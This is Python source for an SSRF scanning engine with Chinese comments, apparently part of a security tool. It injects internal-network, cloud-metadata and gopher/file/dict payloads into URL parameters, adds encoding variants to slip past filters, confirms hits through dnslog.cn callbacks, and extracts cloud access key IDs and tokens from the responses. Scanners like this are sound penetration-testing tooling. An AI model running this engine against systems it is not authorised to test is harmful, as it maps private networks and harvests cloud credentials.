"""
Sentinel-X SSRF 检测引擎（v4）
支持场景：
- 内网地址与端口探测（含 IP 变形绕过）
- 云元数据探测（AWS/阿里云/腾讯云/GCP/Azure/OpenStack/K8s 等）
- 协议走私（file/gopher/dict/ftp/ldap 等）
- DNS 回弹检测（dnslog.cn 或自定义 API）
- 基线对比防误报 + 响应特征识别 + 置信度评分
"""

import asyncio
import difflib
import ipaddress
import os
import random
import re
import urllib.parse
import uuid
from typing import Any, Dict, List, Optional, Tuple

import aiohttp

from core.payload_transformer import PayloadLibrary, PayloadTransformer
from core.vuln_engine.base_engine import BaseVulnEngine
from utils.logger import get_logger

logger = get_logger(__name__)

# 基线响应相似度阈值：低于该值认为发生了有意义的变化
BASELINE_SIMILARITY_THRESHOLD = 0.9


class SSRFEngine(BaseVulnEngine):
    """SSRF 检测引擎（接入 payload 库与变形器）"""

    def __init__(self):
        super().__init__()
        self.vuln_name = "SSRF"
        self.level = "高危"
        self.transformer = PayloadTransformer()

        # 从 payload 库加载全部 SSRF payload
        self.payload_lib = PayloadLibrary.load("ssrf")
        self.payload_groups: Dict[str, List[Dict[str, Any]]] = {
            "internal": PayloadLibrary.payloads("ssrf", type_filter="internal"),
            "metadata": PayloadLibrary.payloads("ssrf", type_filter="metadata"),
            "protocol": PayloadLibrary.payloads("ssrf", type_filter="protocol"),
            "dns_rebind": PayloadLibrary.payloads("ssrf", type_filter="dns_rebind"),
            "port_scan": PayloadLibrary.payloads("ssrf", type_filter="port_scan"),
            "waf_bypass": PayloadLibrary.payloads("ssrf", type_filter="waf_bypass"),
        }

        # 内网地址段（用于组合扫描）
        self.internal_hosts = [
            "127.0.0.1", "localhost", "0.0.0.0",
            "10.0.0.1", "172.16.0.1", "192.168.1.1",
        ]

        # 常见内网端口（20 个）
        self.internal_ports = [
            80, 443, 8080, 8000, 8443, 3306, 6379, 9200, 2375, 9090,
            27017, 22, 3389, 21, 25, 110, 143, 389, 5432, 1521,
        ]

        # 内网响应特征
        self.internal_patterns = [
            r"127\.0\.0\.1",
            r"localhost",
            r"0\.0\.0\.0",
            r"internal",
            r"private",
            r"intranet",
            r"10\.\d+\.\d+\.\d+",
            r"172\.(1[6-9]|2\d|3[01])\.\d+\.\d+",
            r"192\.168\.\d+\.\d+",
            r"::1",
        ]

        # 云元数据特征（按云平台）
        self.metadata_patterns = {
            "aws": [
                r"ami-id",
                r"instance-id",
                r"iam/security-credentials",
                r"user-data",
                r"placement/availability-zone",
            ],
            "aliyun": [
                r"instance-id",
                r"ram/security-credentials",
                r"owner-account-id",
                r"region-id",
            ],
            "tencent": [
                r"instance-id",
                r"cam/security-credentials",
                r"placement/region",
            ],
            "gcp": [
                r"project-id",
                r"service-accounts",
                r"instance/attributes",
                r"token",
            ],
            "azure": [
                r"network/interface",
                r"privateIpAddress",
                r"publicIpAddress",
                r"vmId",
            ],
            "openstack": [
                r"meta_data\.json",
                r"availability_zone",
                r"hostname",
            ],
            "k8s": [
                r"kubelet",
                r"namespaces",
                r"secrets",
                r"api/v1",
            ],
        }

        # 协议响应特征
        self.protocol_patterns = {
            "file": [
                r"root:.*:0:0:",
                r"\[extensions\]",
                r"\[mail\]",
                r"\[fonts\]",
            ],
            "gopher": [
                r"-ERR unknown command",
                r"\+OK",
                r"redis_version",
                r"220.*SMTP",
                r"stats",
                r"VERSION",
            ],
            "dict": [
                r"-ERR unknown command",
                r"\+OK",
                r"redis_version",
                r"stats",
                r"CONFIG",
            ],
            "ftp": [
                r"220.*FTP",
                r"230.*Login successful",
            ],
            "ldap": [
                r"ldap",
                r"invalid DN",
            ],
        }

    async def scan(self, target: str, options: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        """
        执行 SSRF 扫描
        options 支持：
          - SSRF_DNSLOG_DOMAIN: DNS 回弹域名
          - SSRF_DNSLOG_API_KEY: API Key（或完整 API URL）
          - SSRF_DNSLOG_API_URL: 查询 API 地址
          - SSRF_INTERNAL_SCAN: 是否进行内网/端口扫描（默认 True）
          - SSRF_METADATA_SCAN: 是否进行云元数据扫描（默认 True）
          - SSRF_PROTOCOL_SCAN: 是否进行协议走私扫描（默认 True）
          - SSRF_DNS_REBIND_SCAN: 是否进行 DNS 回弹检测（默认 True，但需要配置）
        """
        options = options or {}
        timeout = options.get("timeout", 10)
        verify_ssl = options.get("verify_ssl", False)
        follow_redirects = options.get("follow_redirects", True)
        user_agent = options.get("user_agent", "Mozilla/5.0")

        params = self._extract_params(target)
        if not params:
            return self.build_result(target, None, 0, detail="未发现可测试参数")

        headers = {"User-Agent": user_agent, "Accept": "*/*"}
        if options.get("cookies"):
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in options["cookies"].items())
        if options.get("headers"):
            headers.update(options["headers"])

        timeout_obj = aiohttp.ClientTimeout(total=timeout)
        connector = aiohttp.TCPConnector(ssl=verify_ssl)

        async with self.session_scope(options, timeout_obj=timeout_obj, connector=connector, headers=headers) as session:
            # 获取基线响应
            baseline_text, baseline_status = await self._fetch(session, target, follow_redirects)
            baseline_norm = self._norm_text(baseline_text or "")

            logger.debug(f"基线响应长度={len(baseline_text or '')}, 状态码={baseline_status}")

            # 按优先级执行检测（DNS 回弹可配置，云元数据特征强，协议走私，内网探测）
            detection_funcs = []

            # 1. DNS 回弹（最高优先级，需配置）
            if options.get("SSRF_DNS_REBIND_SCAN", True):
                detection_funcs.append(self._test_dns_rebind)

            # 2. 云元数据
            if options.get("SSRF_METADATA_SCAN", True):
                detection_funcs.append(self._test_metadata)

            # 3. 协议走私
            if options.get("SSRF_PROTOCOL_SCAN", True):
                detection_funcs.append(self._test_protocol)

            # 4. 内网探测
            if options.get("SSRF_INTERNAL_SCAN", True):
                detection_funcs.append(self._test_internal)

            for param, value in params.items():
                for func in detection_funcs:
                    result = await func(session, target, param, value, baseline_text, baseline_status, baseline_norm, options)
                    if result and result.get("confidence", 0) > 0:
                        return result

        return self.build_result(target, None, 0, detail="未发现SSRF")

    # ------------------------------------------------------------------
    # 内网探测
    # ------------------------------------------------------------------
    async def _test_internal(self, session, target, param, value, baseline_text, baseline_status, baseline_norm, options):
        """内网地址 + 常见端口组合探测，含 IP 变形绕过"""
        payloads_to_test = []

        # 从 payload 库 internal 分组获取
        for item in self.payload_groups["internal"]:
            p = item["payload"]
            payloads_to_test.append(p)
            # 应用 URL 安全变形（仅对原始 payload 保留）
            for variant in self.transformer.generate_variants(p, max_variants=2, transformers=["url_encode", "double_url", "case_confuse"]):
                if variant != p:
                    payloads_to_test.append(variant)

        # 从 port_scan 分组获取（已包含常见端口）
        for item in self.payload_groups["port_scan"]:
            p = item["payload"]
            payloads_to_test.append(p)

        # 自定义组合：内网主机 × 20 端口
        for host in self.internal_hosts:
            for port in self.internal_ports:
                payloads_to_test.append(f"http://{host}:{port}")

        # 去重保持顺序
        seen = set()
        unique_payloads = []
        for p in payloads_to_test:
            if p not in seen:
                seen.add(p)
                unique_payloads.append(p)

        # 限制测试数量，避免过多请求（每次扫描最多 80 个内网 payload）
        if len(unique_payloads) > 80:
            unique_payloads = random.sample(unique_payloads, 80)

        for payload in unique_payloads:
            test_url = self._replace_param_raw(target, param, payload)
            resp_text, status = await self._fetch(session, test_url, True)
            if resp_text is None:
                continue

            # 响应必须与基线显著不同（长度或相似度）
            resp_norm = self._norm_text(resp_text)
            similarity = difflib.SequenceMatcher(None, baseline_norm, resp_norm).ratio()
            length_diff = abs(len(resp_text) - len(baseline_text or ""))

            if similarity > BASELINE_SIMILARITY_THRESHOLD and length_diff < 50:
                continue  # 响应与基线几乎相同，不是有效探测

            # 检查是否包含内网特征
            if not self._match_any(resp_text, self.internal_patterns):
                continue

            evidence = {
                "type": "internal",
                "param": param,
                "payload": payload,
                "status_code": status,
                "response_length": len(resp_text),
                "similarity": round(similarity, 3),
                "response_snippet": resp_text[:500],
            }
            return self.build_result(target, evidence, 0.7, detail="SSRF内网探测成功")

        return None

    # ------------------------------------------------------------------
    # 云元数据探测
    # ------------------------------------------------------------------
    async def _test_metadata(self, session, target, param, value, baseline_text, baseline_status, baseline_norm, options):
        """云平台元数据地址探测，提取关键信息"""
        payloads_to_test = []
        for item in self.payload_groups["metadata"]:
            p = item["payload"]
            payloads_to_test.append((p, item.get("cloud", "unknown")))
            # 少量变形（仅 URL 编码类）
            for variant in self.transformer.generate_variants(p, max_variants=1, transformers=["url_encode", "double_url"]):
                if variant != p:
                    payloads_to_test.append((variant, item.get("cloud", "unknown")))

        # 去重
        seen = set()
        unique = []
        for p, cloud in payloads_to_test:
            if (p, cloud) not in seen:
                seen.add((p, cloud))
                unique.append((p, cloud))

        for payload, cloud in unique:
            test_url = self._replace_param_raw(target, param, payload)
            resp_text, status = await self._fetch(session, test_url, True)
            if resp_text is None:
                continue

            # 检查是否符合该云平台的特征
            patterns = self.metadata_patterns.get(cloud, [])
            matched = False
            for pat in patterns:
                if re.search(pat, resp_text, re.IGNORECASE):
                    matched = True
                    break

            # 如果未指定云平台，则尝试所有特征
            if not matched and cloud == "unknown":
                for c, pats in self.metadata_patterns.items():
                    if self._match_any(resp_text, pats):
                        matched = True
                        cloud = c
                        break

            if not matched:
                continue

            # 提取关键信息
            extracted = self._extract_metadata_fields(resp_text, cloud)
            evidence = {
                "type": "metadata",
                "param": param,
                "payload": payload,
                "cloud": cloud,
                "status_code": status,
                "response_length": len(resp_text),
                "extracted": extracted,
                "response_snippet": resp_text[:500],
            }
            return self.build_result(target, evidence, 0.9, detail=f"云元数据泄露 ({cloud})")

        return None

    # ------------------------------------------------------------------
    # 协议走私探测
    # ------------------------------------------------------------------
    async def _test_protocol(self, session, target, param, value, baseline_text, baseline_status, baseline_norm, options):
        """file/gopher/dict 等协议走私检测"""
        payloads_to_test = []
        for item in self.payload_groups["protocol"]:
            p = item["payload"]
            payloads_to_test.append(p)
            # 协议 payload 通常不进行编码变形（可能会破坏协议头），仅对 URL 编码保留
            for variant in self.transformer.generate_variants(p, max_variants=1, transformers=["url_encode"]):
                if variant != p:
                    payloads_to_test.append(variant)

        seen = set()
        unique = []
        for p in payloads_to_test:
            if p not in seen:
                seen.add(p)
                unique.append(p)

        for payload in unique:
            test_url = self._replace_param_raw(target, param, payload)
            resp_text, status = await self._fetch(session, test_url, True)
            if resp_text is None:
                continue

            # 确定协议类型
            proto = self._detect_protocol_from_payload(payload)
            if not proto:
                continue

            patterns = self.protocol_patterns.get(proto, [])
            if not patterns:
                continue

            # 响应中包含协议特征且基线中不存在该特征（防误报）
            for pat in patterns:
                if re.search(pat, resp_text, re.IGNORECASE):
                    # 基线中若已存在相同特征，则忽略
                    if baseline_text and re.search(pat, baseline_text, re.IGNORECASE):
                        continue
                    evidence = {
                        "type": "protocol",
                        "param": param,
                        "payload": payload,
                        "protocol": proto,
                        "status_code": status,
                        "response_length": len(resp_text),
                        "response_snippet": resp_text[:500],
                    }
                    return self.build_result(target, evidence, 0.8, detail=f"协议走私 ({proto})")

        return None

    # ------------------------------------------------------------------
    # DNS 回弹检测
    # ------------------------------------------------------------------
    async def _test_dns_rebind(self, session, target, param, value, baseline_text, baseline_status, baseline_norm, options):
        """通过 dnslog 平台确认目标主动发起 DNS 查询"""
        domain = options.get("SSRF_DNSLOG_DOMAIN") or os.getenv("SSRF_DNSLOG_DOMAIN")
        if not domain:
            return None  # 未配置，跳过

        api_url = options.get("SSRF_DNSLOG_API_URL") or os.getenv("SSRF_DNSLOG_API_URL", "http://dnslog.cn/api/getrecords")
        api_key = options.get("SSRF_DNSLOG_API_KEY") or os.getenv("SSRF_DNSLOG_API_KEY", "")

        # 从 payload 库选择 dns_rebind 模板
        templates = []
        for item in self.payload_groups["dns_rebind"]:
            templates.append(item["payload"])

        if not templates:
            templates = ["http://<callback>/probe"]

        token = uuid.uuid4().hex[:12]
        callback_host = f"{token}.{domain}"

        for tpl in templates:
            payload = tpl.replace("<callback>", callback_host).replace("<hexip>", "0x7f000001")
            test_url = self._replace_param_raw(target, param, payload)
            try:
                async with session.get(test_url, allow_redirects=True) as resp:
                    await resp.read()
            except Exception:
                continue

            # 轮询 API 检查回弹
            for _ in range(options.get("dns_poll_count", 8)):
                await asyncio.sleep(options.get("dns_poll_interval", 1.0))
                try:
                    params = {"token": token}
                    if api_key:
                        params["apikey"] = api_key
                    async with session.get(api_url, params=params) as resp:
                        data = await resp.json(content_type=None)
                    records = data if isinstance(data, list) else data.get("records", [])
                    # 过滤包含 token 的记录
                    hits = [r for r in records if token in str(r)]
                    if hits:
                        evidence = {
                            "type": "dns_rebind",
                            "param": param,
                            "payload": payload,
                            "dnslog_domain": domain,
                            "token": token,
                            "callbacks": str(hits)[:500],
                        }
                        return self.build_result(target, evidence, 0.95, detail=f"DNS回弹确认（{len(hits)} 次解析）")
                except Exception as e:
                    logger.debug(f"DNS API 查询失败: {e}")
                    break
        return None

    # ------------------------------------------------------------------
    # 辅助方法
    # ------------------------------------------------------------------
    async def _fetch(self, session, url, follow_redirects):
        try:
            async with session.get(url, allow_redirects=follow_redirects) as resp:
                return await resp.text(errors='ignore'), resp.status
        except Exception:
            return None, 0

    def _extract_params(self, url):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        return {k: v[0] if isinstance(v, list) else v for k, v in params.items()}

    def _replace_param(self, url, param, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        params[param] = [value]
        new_query = urllib.parse.urlencode(params, doseq=True)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    def _replace_param_raw(self, url, param, value):
        """替换参数值，但保留特殊字符原样（避免对已编码 payload 二次编码）"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = []
        for k, v in params:
            if k == param:
                new_params.append((k, value))
            else:
                new_params.append((k, v))
        new_query = "&".join(f"{k}={v}" for k, v in new_params)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    @staticmethod
    def _norm_text(text: str) -> str:
        """压缩空白，用于相似度比较"""
        return re.sub(r"\s+", " ", text or "")[:20000]

    @staticmethod
    def _match_any(text: str, patterns: List[str]) -> bool:
        for pat in patterns:
            if re.search(pat, text, re.IGNORECASE):
                return True
        return False

    @staticmethod
    def _detect_protocol_from_payload(payload: str) -> Optional[str]:
        m = re.match(r"^(\w+)://", payload)
        if m:
            proto = m.group(1).lower()
            if proto in ("file", "gopher", "dict", "ftp", "ldap"):
                return proto
        return None

    @staticmethod
    def _extract_metadata_fields(text: str, cloud: str) -> Dict[str, Any]:
        """从元数据响应中提取常见字段"""
        fields = {}
        patterns = {
            "instance-id": r"(?:instance-id|instanceId|vmId)\s*[:=]\s*([^\s,]+)",
            "ami-id": r"ami-id\s*[:=]\s*([^\s,]+)",
            "access-key-id": r"(?:AccessKeyId|accessKeyId|access_key_id)\s*[:=]\s*([^\s,]+)",
            "token": r"(?:Token|token)\s*[:=]\s*([^\s,]+)",
            "project-id": r"project-id\s*[:=]\s*([^\s,]+)",
            "private-ip": r"privateIpAddress\s*[:=]\s*([^\s,]+)",
        }
        for key, pat in patterns.items():
            m = re.search(pat, text, re.IGNORECASE)
            if m:
                fields[key] = m.group(1)
        return fields